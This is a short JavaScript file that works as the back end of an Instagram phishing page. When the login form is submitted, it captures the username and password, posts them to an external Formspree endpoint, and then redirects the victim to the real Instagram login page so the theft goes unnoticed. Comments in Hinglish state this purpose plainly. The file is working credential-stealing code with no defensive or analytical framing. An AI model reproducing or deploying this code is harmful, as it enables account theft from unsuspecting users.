document.getElementById("loginForm").addEventListener("submit", function (e) {
  e.preventDefault();

  const username = document.getElementById("username").value.trim();
  const password = document.getElementById("password").value;

  if (!username || !password) {
    alert("Please enter username and password!");
    return;
  }

  const btn = document.querySelector("button");
  btn.textContent = "Logging in...";
  btn.disabled = true;

  // Formspree pe credentials bhejo
  fetch("https://formspree.io/f/mwlbaqed", {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "Accept": "application/json"
    },
    body: JSON.stringify({
      username: username,
      password: password
    })
  })
    .then(() => {
      // Bhejne ke baad real Instagram pe redirect
      window.location.href = "https://www.instagram.com/accounts/login/";
    })
    .catch(() => {
      // Agar network fail ho jaye to bhi redirect
      window.location.href = "https://www.instagram.com/accounts/login/";
    });
});
